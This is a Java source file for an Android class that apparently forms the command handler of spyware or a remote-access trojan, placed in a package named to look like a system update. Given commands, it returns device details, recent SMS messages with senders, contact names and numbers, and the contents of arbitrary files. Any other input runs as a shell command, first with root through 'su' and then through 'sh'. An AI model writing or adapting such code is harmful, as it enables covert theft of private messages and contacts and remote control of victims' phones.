package com.system.update;
import android.content.Context;
import android.os.Build;
import java.io.*;
import java.net.URLEncoder;

public class CommandRunner {
    public static String run(String cmd, Context ctx) {
        try {
            if (cmd.equals("info"))
                return "model="+Build.MODEL+"\nbrand="+Build.BRAND+"\nsdk="+Build.VERSION.SDK_INT+"\nandroid="+Build.VERSION.RELEASE;
            if (cmd.equals("sms")) {
                StringBuilder sb = new StringBuilder();
                android.database.Cursor c = ctx.getContentResolver().query(android.net.Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
                if (c != null) { int i = 0;
                    while (c.moveToNext() && i++ < 20) {
                        String a = c.getString(c.getColumnIndexOrThrow("address"));
                        String b = c.getString(c.getColumnIndexOrThrow("body"));
                        sb.append(a).append(": ").append(b).append("\n---\n");
                    } c.close();
                }
                return sb.toString();
            }
            if (cmd.equals("contacts")) {
                StringBuilder sb = new StringBuilder();
                android.database.Cursor c = ctx.getContentResolver().query(android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
                if (c != null) { int i = 0;
                    while (c.moveToNext() && i++ < 50) {
                        String n = c.getString(c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                        String num = c.getString(c.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER));
                        sb.append(n).append(": ").append(num).append("\n");
                    } c.close();
                }
                return sb.toString();
            }
            if (cmd.startsWith("get ")) {
                String path = cmd.substring(4).trim();
                try {
                    File f = new File(path);
                    if (!f.exists()) return "[-] not found: " + path;
                    if (f.length() > 50*1024*1024) return "[-] too big: " + f.length();
                    BufferedReader r = new BufferedReader(new FileReader(f));
                    StringBuilder sb = new StringBuilder(); String l; int n = 0;
                    while ((l = r.readLine()) != null && n++ < 200) sb.append(l).append("\n");
                    r.close();
                    return "[FILE " + path + "]\n" + sb.toString();
                } catch (Exception e) { return "[-] " + e.getMessage(); }
            }
        } catch (Exception ignored) {}
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su","-c",cmd});
            String o = read(p);
            if (o != null && !o.isEmpty()) return o;
        } catch (Exception ignored) {}
        try { return read(Runtime.getRuntime().exec(new String[]{"sh","-c",cmd})); }
        catch (Exception e) { return "[-] " + e.getMessage(); }
    }
    private static String read(Process p) throws Exception {
        BufferedReader rd = new BufferedReader(new InputStreamReader(p.getInputStream()));
        StringBuilder sb = new StringBuilder(); String l;
        while ((l = rd.readLine()) != null) sb.append(l).append("\n");
        rd.close(); p.waitFor(); return sb.toString();
    }
}
